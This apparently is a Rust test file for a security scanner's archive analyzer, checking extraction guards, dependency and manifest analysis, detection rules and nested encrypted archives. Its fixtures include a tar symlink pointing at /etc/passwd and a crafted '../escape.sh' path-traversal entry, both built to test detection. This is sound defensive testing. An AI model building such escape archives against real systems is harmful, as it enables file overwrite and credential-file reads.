use super::*;
use crate::Evidence;
use crate::capabilities::CapabilityMapper;
use guards::{ExtractionGuard, MAX_FILE_COUNT, sanitize_entry_path};
use std::fs::File;
use std::io::{Cursor, Write};

// Import external crate types (our modules shadow these names)
use ::tar;
use ::zip;

/// 1 when the extraction guards recorded a non-empty `archive_guard.<key>`
/// list on `report`, else 0.
fn guard_recorded(report: &AnalysisReport, key: &str) -> usize {
    usize::from(
        report
            .values_tree
            .as_deref()
            .and_then(|tree| tree.get("archive_guard"))
            .and_then(|guard| guard.get(key))
            .and_then(serde_json::Value::as_array)
            .is_some_and(|list| !list.is_empty()),
    )
}

/// The extraction-guard metric `name` on `report`.
fn guard_metric(report: &AnalysisReport, name: &str) -> Option<f64> {
    report.filefacts_metrics.as_ref()?.get(name).copied()
}

#[test]
fn symlink_escape_is_not_excused_by_names() {
    fn escape_findings(file_name: &str, link: &str, members: &[(&str, &[u8])]) -> usize {
        let mut archive = tar::Builder::new(Vec::new());
        for (name, body) in members {
            let mut header = tar::Header::new_gnu();
            header.set_size(body.len() as u64);
            header.set_mode(0o644);
            archive.append_data(&mut header, name, *body).unwrap();
        }
        let mut header = tar::Header::new_gnu();
        header.set_entry_type(tar::EntryType::Symlink);
        header.set_size(0);
        header.set_mode(0o777);
        archive
            .append_link(&mut header, link, "/etc/passwd")
            .unwrap();
        let tar_bytes = archive.into_inner().unwrap();
        let bytes = if file_name.ends_with(".zst") {
            zstd::encode_all(&tar_bytes[..], 0).unwrap()
        } else {
            tar_bytes
        };
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join(file_name);
        std::fs::write(&path, bytes).unwrap();
        let report = ArchiveAnalyzer::new()
            .with_capability_mapper(CapabilityMapper::empty())
            .analyze(&path)
            .unwrap();
        guard_recorded(&report, "symlink_escapes")
    }

    assert_eq!(
        escape_findings("update.tar", "data/evil", &[]),
        1,
        "control"
    );
    assert_eq!(
        escape_findings("update.tar", "testdata/evil", &[]),
        1,
        "a testdata/ directory in the archive"
    );
    assert_eq!(
        escape_findings("foo-1.0-1-x86_64.pkg.tar.zst", "data/evil", &[]),
        1,
        "an Arch package file name without an Arch package inside"
    );
    assert_eq!(
        escape_findings("docker.io_library_alpine.tar", "data/evil", &[]),
        1,
        "a container-registry file name without an image inside"
    );

    assert_eq!(
        escape_findings(
            "foo-1.0-1-x86_64.pkg.tar.zst",
            "usr/lib/libfoo.so",
            &[
                (".PKGINFO", b"pkgname = foo\npkgver = 1.0-1\n"),
                (".MTREE", b""),
            ]
        ),
        0,
        "a real Arch package may link out of the extraction root"
    );
    assert_eq!(
        escape_findings(
            "alpine.tar",
            "usr/lib/libfoo.so",
            &[
                (
                    "manifest.json",
                    br#"[{"Config":"c.json","RepoTags":["alpine:3"],"Layers":[]}]"#
                ),
                ("repositories", br#"{"alpine":{"3":"c"}}"#),
            ]
        ),
        0,
        "a `docker save` image may link out of the extraction root"
    );
}

/// Builds a tar the way `tar -cf x.tar .` does -- a leading `./` entry for
/// the directory itself -- and asserts it is not reported as zip-slip,
/// while a sibling tar carrying a real `../` escape still is.
#[test]
fn tar_dot_slash_root_entry_is_not_zip_slip() {
    fn traversal_findings(names: &[&str]) -> usize {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("sample.tar");
        let mut archive = tar::Builder::new(File::create(&path).unwrap());
        for name in names {
            let body = b"placeholder contents\n";
            let mut header = tar::Header::new_gnu();
            header.set_size(if name.ends_with('/') {
                0
            } else {
                body.len() as u64
            });
            header.set_mode(0o644);
            header.set_entry_type(if name.ends_with('/') {
                tar::EntryType::Directory
            } else {
                tar::EntryType::Regular
            });
            // Written straight into the header block: the `tar` crate's
            // `append_data` refuses a `..` path, which is exactly the entry
            // the escape half of this test needs.
            let raw = header.as_gnu_mut().unwrap();
            raw.name[..name.len()].copy_from_slice(name.as_bytes());
            header.set_cksum();
            let payload: &[u8] = if name.ends_with('/') { b"" } else { body };
            archive.append(&header, payload).unwrap();
        }
        archive.finish().unwrap();
        drop(archive);
        let report = ArchiveAnalyzer::new()
            .with_capability_mapper(CapabilityMapper::empty())
            .analyze(&path)
            .unwrap();
        guard_recorded(&report, "path_traversals")
    }

    assert_eq!(
        traversal_findings(&["./", "./library.c", "./library.h"]),
        0,
        "`./` names the extraction root, not an escape from it"
    );
    assert_eq!(
        traversal_findings(&["./", "./library.c", "../escape.sh"]),
        1,
        "a genuine `../` entry must still be reported"
    );
}

#[test]
fn archive_go_workspace_metadata_reaches_dependency_context() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("workspace.tar");
    let mut archive = tar::Builder::new(File::create(&path).unwrap());
    for (name, source) in [
        (
            "go.work",
            "use ./app\nreplace example.test/lib => example.test/reviewed v2.0.0\n",
        ),
        (
            "app/go.mod",
            "module app\nrequire example.test/lib v1.0.0\nrequire example.test/local v1.0.0\nreplace example.test/local => ../local\n",
        ),
        (
            "app/go.sum",
            "example.test/reviewed v2.0.0/go.mod h1:METADATA\nexample.test/lib v9.0.0 h1:HISTORY\n",
        ),
        ("go.work.sum", "example.test/reviewed v2.0.0 h1:TREE\n"),
        ("local/go.mod", "module example.test/local\n"),
        (
            "vendored/go.mod",
            "module vendorapp\nrequire example.test/bundled v1.0.0\n",
        ),
        (
            "vendored/vendor/modules.txt",
            "# example.test/bundled v1.0.0\n## explicit\nexample.test/bundled\n",
        ),
        (
            "vendored/vendor/example.test/bundled/library.go",
            "package bundled\nfunc Version() string { return \"test\" }\n",
        ),
    ] {
        let mut header = tar::Header::new_gnu();
        header.set_size(source.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        archive
            .append_data(&mut header, name, source.as_bytes())
            .unwrap();
    }
    archive.finish().unwrap();
    drop(archive);
    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze(&path)
        .unwrap();
    let members: Vec<_> = report
        .files
        .iter()
        .map(|f| filefacts::package_context::ReferenceMember {
            path: &f.path,
            references: f
                .filefacts
                .as_ref()
                .map_or(&[][..], |v| v.references.as_slice()),
        })
        .collect();
    let context = filefacts::package_context::go_dependency_context(
        &members,
        &filefacts::package_context::ContextLimits::default(),
    );
    let dependencies: Vec<_> = context
        .values()
        .flatten()
        .filter(|r| r.kind == filefacts::RefKind::Dependency)
        .collect();
    assert_eq!(dependencies.len(), 1);
    assert_eq!(
        dependencies[0].locator,
        filefacts::RefLocator::Purl("pkg:golang/example.test/reviewed@v2.0.0".into())
    );
    assert_eq!(dependencies[0].pinned_hash.as_ref().unwrap().value, "TREE");
    assert_eq!(
        context
            .values()
            .flatten()
            .filter(|r| r.kind == filefacts::RefKind::Local)
            .count(),
        2
    );
}

#[test]
fn archive_manifest_retains_filefacts_identity_claims() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("bundle.zip");
    let manifest = br#"{"name":"example-package","version":"1.2.3","author":"Example Publisher"}"#;
    let mut zip = zip::ZipWriter::new(File::create(&path).unwrap());
    zip.start_file(
        "package/package.json",
        zip::write::SimpleFileOptions::default(),
    )
    .unwrap();
    zip.write_all(manifest).unwrap();
    zip.finish().unwrap();
    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze(&path)
        .unwrap();
    let member = report
        .files
        .iter()
        .find(|file| file.path.ends_with("package/package.json"))
        .expect("manifest member");
    let expected =
        crate::analysis_context::AnalysisContext::open(Path::new("package.json"), manifest)
            .identity()
            .expect("standalone manifest identity");
    assert_eq!(expected.name.as_ref().unwrap().value, "example-package");
    assert_eq!(expected.name.as_ref().unwrap().source, "npm.name");
    assert_eq!(
        serde_json::to_value(&member.identity).unwrap(),
        serde_json::to_value(Some(expected)).unwrap(),
        "archive member must preserve the same manifest claims as standalone extraction",
    );
}

fn pkg_json_member(deps: &[&str]) -> FileAnalysis {
    let mut f = FileAnalysis::new(
        0,
        "package/package.json".into(),
        "package.json".into(),
        String::new(),
        0,
    );
    for d in deps {
        f.kv.insert(
            format!("dependencies.{d}"),
            serde_json::Value::String("^1.0.0".into()),
        );
    }
    f
}

fn code_member(specifiers: &[&str]) -> FileAnalysis {
    let mut f = FileAnalysis::new(
        1,
        "package/dist/index.js".into(),
        "javascript".into(),
        String::new(),
        0,
    );
    f.imports = specifiers
        .iter()
        .map(|s| crate::types::Import::new(*s, None))
        .collect();
    f
}

fn report_with(files: Vec<FileAnalysis>) -> AnalysisReport {
    let mut r = AnalysisReport::new(TargetInfo::default());
    r.files = files;
    r
}

#[test]
fn phantom_dep_counts_unimported_runtime_dep() {
    // @turbopuffer is imported (incl. a subpath); easy-day-js is declared
    // but never imported → exactly one phantom.
    let report = report_with(vec![
        pkg_json_member(&["@turbopuffer/turbopuffer", "easy-day-js"]),
        code_member(&["@turbopuffer/turbopuffer/resources/custom", "node:crypto"]),
    ]);
    assert_eq!(compute_unused_runtime_deps(&report), Some(1));
}

/// The compact-retention path clears `FileAnalysis::imports` on every
/// member and keeps only the precompacted names, so a member reaching this
/// function that way carries no live imports at all. That is what every
/// scan-worker caller does, and it silently zeroed this metric: with no
/// imports observed the "cannot distinguish unused from unparsed" guard
/// returned `None`, and the phantom-dependency trait — and the hostile
/// composite built on it — could never fire outside plain `cleave`.
#[test]
fn phantom_dep_reads_precompacted_imports() {
    let mut code = code_member(&["dayjs/plugin/utc"]);
    // Mirror `precompact_member_facts`: names survive, the vector does not.
    code.precompact_facts = Some(crate::types::compact::compact_facts_from_parts(
        &code, false,
    ));
    code.imports = Vec::new();

    let report = report_with(vec![pkg_json_member(&["dayjs", "easy-day-js"]), code]);
    // `dayjs` is imported via a subpath, `easy-day-js` never → one phantom.
    assert_eq!(compute_unused_runtime_deps(&report), Some(1));
}

#[test]
fn phantom_dep_zero_when_all_imported() {
    let report = report_with(vec![
        pkg_json_member(&["dayjs"]),
        code_member(&["dayjs/plugin/utc"]),
    ]);
    assert_eq!(compute_unused_runtime_deps(&report), Some(0));
}

#[test]
fn phantom_dep_ignores_manifest_self_reported_imports() {
    // The manifest member also carries its declared deps as `imports`
    // (engine surfaces them for `type: import`); those must not count as
    // real usage, or every dep would look used.
    let mut manifest = pkg_json_member(&["easy-day-js"]);
    manifest.imports = vec![crate::types::Import::new("easy-day-js", None)];
    let report = report_with(vec![manifest, code_member(&["@turbopuffer/turbopuffer"])]);
    assert_eq!(compute_unused_runtime_deps(&report), Some(1));
}

#[test]
fn phantom_dep_none_without_imports() {
    // No code imports observed → cannot conclude; emit nothing.
    let report = report_with(vec![pkg_json_member(&["easy-day-js"])]);
    assert_eq!(compute_unused_runtime_deps(&report), None);
}

#[test]
fn phantom_dep_none_without_manifest() {
    let report = report_with(vec![code_member(&["dayjs"])]);
    assert_eq!(compute_unused_runtime_deps(&report), None);
}

fn write_test_traits(yaml: &str) -> tempfile::NamedTempFile {
    let mut file = tempfile::NamedTempFile::new().expect("create temp yaml");
    file.write_all(yaml.as_bytes()).expect("write temp yaml");
    file
}

fn archive_scope_test_finding(id: &str, location: Option<&str>) -> Finding {
    Finding {
        id: id.into(),
        evidence: vec![Evidence {
            location: location.map(str::to_string),
            ..Evidence::default()
        }],
        ..Finding::default()
    }
}

#[test]
fn archive_member_locations_preserve_offsets_and_locate_unpositioned_evidence() {
    let mut offset_finding = archive_scope_test_finding("offset", Some("0x10"));
    locate_archive_member_finding(&mut offset_finding, "a.js");
    assert_eq!(
        offset_finding.evidence[0].location.as_deref(),
        Some("archive:a.js:0x10")
    );

    let mut unlocated_finding = archive_scope_test_finding("unlocated", None);
    locate_archive_member_finding(&mut unlocated_finding, "b.js");
    assert_eq!(
        unlocated_finding.evidence[0].location.as_deref(),
        Some("archive:b.js")
    );

    let mut root_finding = archive_scope_test_finding("root", None);
    locate_archive_root_findings(std::slice::from_mut(&mut root_finding));
    assert_eq!(
        root_finding.evidence[0].location.as_deref(),
        Some("archive:")
    );
}

#[test]
fn archive_member_downgrade_refreshes_aggregate_without_hiding_runtime_code() {
    let yaml = r#"
defaults:
  for: [zip, python]
  platforms: [unix, windows]
traits:
  - id: "test/member::encoded"
    desc: "encoded execution"
    crit: suspicious
    if: {type: raw, substr: "PAYLOAD"}
    downgrade:
      scope: archive
      all:
        - id: "test/gate::static-reader"
        - type: path
          regex: '(^|/)tests/fixtures/'
  - id: "test/gate::static-reader"
    desc: "static reader"
    crit: notable
    if: {type: text, substr: "READER"}
"#;
    for (runtime, own_payload, expected) in [
        (false, false, Criticality::Notable),
        (true, false, Criticality::Suspicious),
        (false, true, Criticality::Suspicious),
    ] {
        let traits_file = write_test_traits(yaml);
        let mapper = CapabilityMapper::from_yaml(traits_file.path()).expect("load mapper");
        let mut report = AnalysisReport::new(TargetInfo {
            path: if own_payload {
                "/ordinary/outer.zip"
            } else {
                "/tests/fixtures/outer.zip"
            }
            .to_string(),
            file_type: "zip".to_string(),
            size_bytes: if own_payload { 7 } else { 4 },
            ..TargetInfo::default()
        });
        let mut finding = archive_scope_test_finding("test/member::encoded", None);
        finding.crit = Criticality::Suspicious;
        report.findings.push(finding.clone());
        let mut gate = archive_scope_test_finding("test/gate::static-reader", None);
        gate.crit = Criticality::Notable;
        report.findings.push(gate);
        for path in ["pkg/tests/fixtures/payload.py", "pkg/src/runtime.py"] {
            if path.contains("runtime") && !runtime {
                continue;
            }
            let mut member =
                FileAnalysis::new(0, path.to_string(), "python".to_string(), String::new(), 0);
            member.findings.push(finding.clone());
            report.files.push(member);
        }
        let bytes = if own_payload {
            b"PAYLOAD".as_slice()
        } else {
            b"ROOT".as_slice()
        };
        if own_payload {
            assert!(
                mapper
                    .evaluate_traits_with_ast(&report, bytes, None, None, None)
                    .iter()
                    .any(|f| f.id.as_ref() == "test/member::encoded"),
                "container-owned raw detection must match the supplied bytes"
            );
        }
        ArchiveAnalyzer::new()
            .with_capability_mapper(mapper)
            .evaluate_container_findings(&mut report, bytes, FileType::Zip, Ahead::default());
        let aggregate = report
            .findings
            .iter()
            .find(|f| f.id.as_ref() == "test/member::encoded")
            .expect("aggregate retained");
        assert_eq!(
            aggregate.crit, expected,
            "runtime={runtime}, own_payload={own_payload}"
        );
        let fixture = report
            .files
            .iter()
            .find(|f| f.path.contains("tests/fixtures"))
            .expect("fixture retained");
        assert_eq!(fixture.findings[0].crit, Criticality::Notable);
    }
}

#[test]
fn member_paths_are_relative_to_their_container_in_either_spelling() {
    for (container, member, expected) in [
        ("in.jar", "in.jar!a/B.class", "a/B.class"),
        ("mid.zip!in.jar", "mid.zip!in.jar!a/B.class", "a/B.class"),
        ("mid.zip!in.jar", "mid.zip!!in.jar!!x.zip!!y", "x.zip!y"),
        ("/tmp/out.zip", "/tmp/out.zip!!in.jar", "in.jar"),
        ("in.jar", "in.jar##xor@0x10", "##xor@0x10"),
        // Not under the container: already relative, or a mere namesake.
        ("/tmp/out.zip", "in.jar!B.class", "in.jar!B.class"),
        ("lib", "library/a.py", "library/a.py"),
    ] {
        assert_eq!(
            archive_member_relative_path(container, member),
            expected,
            "{member} in {container}"
        );
    }
}

/// An archive's own findings and its members' join under `scope: archive`
/// however the archive was reached: read in memory, extracted to disk because
/// its container is encrypted, or nested deeper than one level.
#[test]
fn nested_archive_composites_do_not_depend_on_how_it_was_reached() {
    use zip::unstable::write::FileOptionsExt;

    let yaml = r#"
traits:
  - id: "test/nested::own-entry"
    desc: "entry list marker"
    crit: notable
    for: [jar]
    platforms: [all]
    if: {type: raw, substr: "marker-entry.dat"}
  - id: "test/nested::member-text"
    desc: "member marker"
    crit: notable
    for: [javascript]
    platforms: [all]
    if: {type: text, substr: "MEMBER_MARKER"}
  - id: "test/nested::temporary-path"
    desc: "extraction directory leaked"
    crit: notable
    for: [jar]
    platforms: [all]
    if: {type: path, substr: "cleave-archive-"}
composite_rules:
  - id: "test/nested::joined"
    desc: "archive joined with its member"
    crit: suspicious
    for: [jar, javascript]
    platforms: [all]
    scope: archive
    all:
      - id: "test/nested::own-entry"
      - id: "test/nested::member-text"
"#;
    type Options = zip::write::SimpleFileOptions;
    let stored = Options::default().compression_method(zip::CompressionMethod::Stored);
    let zip_of = |options: Options, members: &[(&str, &[u8])]| {
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (name, data) in members {
            zip.start_file(*name, options).unwrap();
            zip.write_all(data).unwrap();
        }
        zip.finish().unwrap().into_inner()
    };
    let jar = zip_of(
        stored,
        &[
            ("META-INF/MANIFEST.MF", &b"Manifest-Version: 1.0\n"[..]),
            ("marker-entry.dat", b"0"),
            ("run.js", b"var a = 'MEMBER_MARKER'; console.log(a);\n"),
        ],
    );
    let encrypted = stored.with_deprecated_encryption(b"infected").unwrap();
    let plain = zip_of(stored, &[("in.jar", &jar)]);
    let traits_file = write_test_traits(yaml);
    let dir = tempfile::tempdir().unwrap();
    for (name, bytes, member) in [
        ("plain.zip", plain.clone(), "in.jar"),
        (
            "encrypted.zip",
            zip_of(encrypted, &[("in.jar", &jar)]),
            "in.jar",
        ),
        (
            "deep.zip",
            zip_of(stored, &[("mid.zip", &plain)]),
            "mid.zip!!in.jar",
        ),
        (
            "deep-encrypted.zip",
            zip_of(encrypted, &[("mid.zip", &plain)]),
            "mid.zip!!in.jar",
        ),
    ] {
        let path = dir.path().join(name);
        std::fs::write(&path, bytes).unwrap();
        let report = ArchiveAnalyzer::new()
            .with_capability_mapper(CapabilityMapper::from_yaml(traits_file.path()).unwrap())
            .with_zip_passwords(vec!["infected".to_string()])
            .analyze(&path)
            .unwrap();
        let jar = report
            .files
            .iter()
            .find(|file| file.path.replace("!!", "!") == member.replace("!!", "!"))
            .expect("inner jar reported");
        let fired = |id: &str| jar.findings.iter().any(|f| f.id.as_ref() == id);
        assert!(fired("test/nested::joined"), "{name}: {:?}", jar.findings);
        assert!(!fired("test/nested::temporary-path"), "{name}");
    }
}

#[test]
fn container_composites_attribute_member_evidence_to_archive_paths() {
    let yaml = r#"
defaults:
  for: [zip, javascript]
  platforms: [unix, windows, macos]
traits:
  - id: "test/archive::member-a"
    desc: "member A marker"
    crit: baseline
    if:
      type: string_literal
      exact: "a"
  - id: "test/archive::member-b"
    desc: "member B marker"
    crit: baseline
    if:
      type: string_literal
      exact: "b"
  - id: "test/archive::nested-c"
    desc: "nested C marker"
    crit: baseline
    if:
      type: string_literal
      exact: "c"
composite_rules:
  - id: "test/archive::same-archive-members"
    desc: "two direct members of one archive"
    crit: suspicious
    scope: archive
    all:
      - id: "test/archive::member-a"
      - id: "test/archive::member-b"
  - id: "test/archive::no-cross-nested-archive"
    desc: "direct and nested archive members"
    crit: suspicious
    scope: archive
    all:
      - id: "test/archive::member-a"
      - id: "test/archive::nested-c"
"#;
    let traits_file = write_test_traits(yaml);
    let mapper = CapabilityMapper::from_yaml(traits_file.path()).expect("load test mapper");
    let archive = tempfile::NamedTempFile::new().expect("create archive path");
    let archive_path = archive.path().to_string_lossy().into_owned();
    let mut report = AnalysisReport::new(TargetInfo {
        path: archive_path.clone(),
        file_type: "zip".to_string(),
        size_bytes: 4,
        ..TargetInfo::default()
    });

    for (id, path, location) in [
        ("test/archive::member-a", "a.js", Some("0x10")),
        ("test/archive::member-b", "b.js", None),
        ("test/archive::nested-c", "inner.zip!!c.js", Some("0x20")),
    ] {
        let mut member = FileAnalysis::new(
            0,
            format!("{archive_path}!!{path}"),
            "javascript".to_string(),
            String::new(),
            0,
        );
        member
            .findings
            .push(archive_scope_test_finding(id, location));
        report.files.push(member);
    }

    ArchiveAnalyzer::new()
        .with_capability_mapper(mapper)
        .evaluate_container_findings(&mut report, b"ROOT", FileType::Zip, Ahead::default());

    assert!(
        report
            .findings
            .iter()
            .any(|finding| finding.id.as_ref() == "test/archive::same-archive-members"),
        "separate direct members should join at their containing archive scope"
    );
    let same_archive = report
        .findings
        .iter()
        .find(|finding| finding.id.as_ref() == "test/archive::same-archive-members")
        .expect("same archive composite");
    let locations: Vec<_> = same_archive
        .evidence
        .iter()
        .filter_map(|evidence| evidence.location.as_deref())
        .collect();
    assert!(locations.contains(&"archive:a.js:0x10"));
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id.as_ref() == "test/archive::no-cross-nested-archive"),
        "direct and nested members must not join across the nested archive boundary"
    );
}

fn make_archive_test_mapper() -> crate::capabilities::CapabilityMapper {
    let yaml = r#"
defaults:
  for: [binaries, scripts, source, manifests, documents, media, data, tar, zip, npm, whl]
  platforms: [unix, windows, macos]

traits:
  - id: "test/archive::package-json-basename"
    desc: "package.json basename"
    crit: baseline
    if:
      type: basename
      exact: "package.json"

  - id: "test/archive::setup-py-basename"
    desc: "setup.py basename"
    crit: baseline
    if:
      type: basename
      exact: "setup.py"

  - id: "test/archive::exe-extension-basename"
    desc: "exe basename"
    crit: notable
    if:
      type: basename
      regex: "\\.exe$"

  - id: "test/archive::dll-extension-basename"
    desc: "dll basename"
    crit: notable
    if:
      type: basename
      regex: "\\.dll$"

  - id: "test/archive::png-extension-basename"
    desc: "png basename"
    crit: notable
    if:
      type: basename
      regex: "\\.png$"

composite_rules:
  - id: "test/supply-chain::npm-package-with-exe"
    desc: "NPM package with embedded exe"
    crit: suspicious
    # Cross-file by design: the manifest and the binary are
    # different archive members, so this must opt in to pooling.
    scope: archive
    all:
      - id: "test/archive::package-json-basename"
      - id: "test/archive::exe-extension-basename"

  - id: "test/supply-chain::python-package-with-dll"
    desc: "Python package with embedded dll"
    crit: suspicious
    # Cross-file by design: the manifest and the binary are
    # different archive members, so this must opt in to pooling.
    scope: archive
    all:
      - id: "test/archive::setup-py-basename"
      - id: "test/archive::dll-extension-basename"

  - id: "test/supply-chain::npm-package-with-image"
    desc: "NPM package with embedded image"
    crit: notable
    # Cross-file by design: the manifest and the binary are
    # different archive members, so this must opt in to pooling.
    scope: archive
    all:
      - id: "test/archive::package-json-basename"
      - id: "test/archive::png-extension-basename"
"#;
    let file = write_test_traits(yaml);
    crate::capabilities::CapabilityMapper::from_yaml(file.path()).expect("load archive mapper")
}

#[test]
fn test_new() {
    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    assert_eq!(analyzer.max_depth, 3);
    assert_eq!(analyzer.current_depth, 0);
}

#[test]
fn test_default() {
    let analyzer = ArchiveAnalyzer::default();
    assert_eq!(analyzer.max_depth, 3);
    assert_eq!(analyzer.current_depth, 0);
}

#[test]
fn test_with_depth() {
    let analyzer = ArchiveAnalyzer::new().with_depth(5);
    assert_eq!(analyzer.current_depth, 5);
}

#[test]
fn archive_analyzer_config_applies_analysis_options() {
    let options = crate::AnalysisOptions {
        all_files: true,
        max_memory_file_size: 42,
        ..crate::AnalysisOptions::default()
    };

    let analyzer =
        ArchiveAnalyzerConfig::from_analysis_options(&options).apply(ArchiveAnalyzer::new());

    assert_eq!(analyzer.max_memory_file_size, 42);
    assert!(
        analyzer
            .analysis_options
            .as_ref()
            .is_some_and(|opts| opts.all_files)
    );
}

#[test]
fn test_calculate_sha256() {
    let _analyzer = ArchiveAnalyzer::new();
    let data = b"test data";
    let hash = calculate_sha256(data);
    assert_eq!(hash.len(), 64); // SHA256 is 64 hex characters
    assert_eq!(
        hash,
        "916f0027a575074ce72a331777c3478d6513f786a591bd892da1a577bf2335f9"
    );
}

#[test]
fn go_module_download_retains_package_type_and_analyzes_members() {
    let dir = tempfile::tempdir().unwrap();
    // A proxy response can be stored under its digest with no extension.
    let path = dir.path().join("download");
    let mut zip = zip::ZipWriter::new(File::create(&path).unwrap());
    let options = zip::write::SimpleFileOptions::default();
    for (name, bytes) in [
        ("go.mod", "module example.com/hello\n\ngo 1.23\n"),
        (
            "hello.go",
            "package hello\nfunc Hello() string { return \"hello\" }\n",
        ),
    ] {
        zip.start_file(format!("example.com/hello@v1.2.3/{name}"), options)
            .unwrap();
        zip.write_all(bytes.as_bytes()).unwrap();
    }
    zip.finish().unwrap();
    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze(&path)
        .unwrap();
    assert_eq!(report.target.file_type, "go_module");
    for (suffix, kind) in [("go.mod", "go.mod"), ("hello.go", "go")] {
        let member = report
            .files
            .iter()
            .find(|f| f.path.ends_with(suffix))
            .expect("Go module member must be analyzed");
        assert_eq!(member.file_type, kind);
    }
    let kind = crate::composite_rules::FileType::from_str(&report.target.file_type);
    assert!(kind.is_package());
    assert!(kind.is_archive());
}

#[test]
fn identical_archives_share_members_but_keep_their_own_root() {
    assert!(shareable_walk(FileType::Zip));
    assert!(!shareable_walk(FileType::Gz));

    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    zip.start_file("hello.sh", zip::write::SimpleFileOptions::default())
        .unwrap();
    zip.write_all(b"#!/bin/sh\necho hello").unwrap();
    let bytes = zip.finish().unwrap().into_inner();
    let hash = calculate_sha256(&bytes);
    let options = crate::AnalysisOptions::default();
    let analyzer = ArchiveAnalyzer::new().with_capability_mapper(CapabilityMapper::empty());
    let acquire = || {
        crate::analysis_cache::acquire_archive_flight(
            &hash,
            "zip",
            &options,
            analyzer.engine.settings(),
        )
    };
    let owner = acquire();
    let follower = acquire();
    let observer = acquire();
    assert!(owner.is_owner());
    assert!(!follower.is_owner());
    let first = analyzer
        .analyze_archive_bytes(&bytes, Path::new("first.zip"), None, Some(owner), None)
        .unwrap();
    let shared = observer.wait().expect("complete walk published");
    assert!(shared.filefacts.is_none());
    assert!(shared.files.iter().any(|file| file.path == "hello.sh"));
    let second = analyzer
        .analyze_archive_bytes(&bytes, Path::new("second.zip"), None, Some(follower), None)
        .unwrap();
    assert_eq!(first.target.sha256, second.target.sha256);
    for (report, name) in [(&first, "first.zip"), (&second, "second.zip")] {
        assert_eq!(report.target.path, name);
        assert_eq!(
            report.values_tree.as_ref().unwrap()["file"]["basename"],
            name
        );
        assert!(report.files.iter().any(|file| file.path == "hello.sh"));
    }
}

#[test]
fn test_analyze_zip_with_shell_script() {
    // Create a test ZIP with a shell script inside
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("test.zip");

    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);

    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);
    zip.start_file("test.sh", options).unwrap();
    zip.write_all(b"#!/bin/sh\necho 'hello'").unwrap();
    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&zip_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert_eq!(report.target.file_type, "zip");
}

#[test]
fn source_jar_keeps_sources_past_the_compiled_jar_resource_cap() {
    let temp_dir = tempfile::tempdir().unwrap();
    let path = temp_dir.path().join("library-sources.jar");
    let mut zip = zip::ZipWriter::new(File::create(&path).unwrap());
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    zip.start_file("META-INF/MANIFEST.MF", options).unwrap();
    zip.write_all(b"Manifest-Version: 1.0\n").unwrap();
    for i in 0..115 {
        zip.start_file(format!("example/Source{i}.java"), options)
            .unwrap();
        zip.write_all(format!("class Source{i} {{}}\n").as_bytes())
            .unwrap();
    }
    zip.start_file("example/ZLast.java", options).unwrap();
    zip.write_all(b"class ZLast {}\n").unwrap();
    zip.finish().unwrap();

    let report = ArchiveAnalyzer::new().analyze(&path).unwrap();
    assert_eq!(report.target.file_type, "jar");
    assert!(
        report
            .files
            .iter()
            .any(|file| file.path.ends_with("example/ZLast.java"))
    );
}

/// A zip with no bytecode must not be treated as a Java archive.
///
/// `analyze_jar_archive` samples "non-class files" as if they were a JAR's
/// incidental resources. For a package with no bytecode that set is the
/// whole payload, and the sample used to truncate it in walkdir order --
/// so a members list longer than the cap silently lost whatever sorted
/// last. Here that is `zz-late/package.json`, the file a package verdict
/// leans on hardest.
#[test]
fn non_java_zip_keeps_late_sorting_manifest() {
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("pkg.zip");

    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    // Comfortably more members than the old cap, none of them Java.
    for i in 0..150 {
        zip.start_file(format!("aa-bulk/mod{i}.js"), options)
            .unwrap();
        zip.write_all(b"export const x = 1;\n").unwrap();
    }
    // Sorts after every bulk member under any ordering the walk produces.
    zip.start_file("zz-late/package.json", options).unwrap();
    zip.write_all(br#"{"name":"late","version":"1.0.0"}"#)
        .unwrap();
    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let report = analyzer.analyze(&zip_path).expect("analysis succeeds");

    assert!(
        report
            .files
            .iter()
            .any(|f| f.path.ends_with("zz-late/package.json")),
        "manifest was dropped from a {}-member non-Java zip; files: {}",
        151,
        report.files.len()
    );
}

/// The compiled-JAR sampler requires a bytecode member.
#[test]
fn compiled_jar_routing_requires_bytecode_members() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("index.js"), b"1").unwrap();
    assert!(!contains_java_members(dir.path()));

    std::fs::write(dir.path().join("Main.class"), b"\xca\xfe\xba\xbe").unwrap();
    assert!(contains_java_members(dir.path()));

    let manifest_dir = tempfile::tempdir().unwrap();
    let meta = manifest_dir.path().join("META-INF");
    std::fs::create_dir_all(&meta).unwrap();
    std::fs::write(meta.join("MANIFEST.MF"), b"Manifest-Version: 1.0\n").unwrap();
    assert!(!contains_java_members(manifest_dir.path()));
}

#[test]
fn test_max_depth_exceeded() {
    let analyzer = ArchiveAnalyzer::new().with_depth(3);

    // Create a temporary ZIP file
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("test.zip");

    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
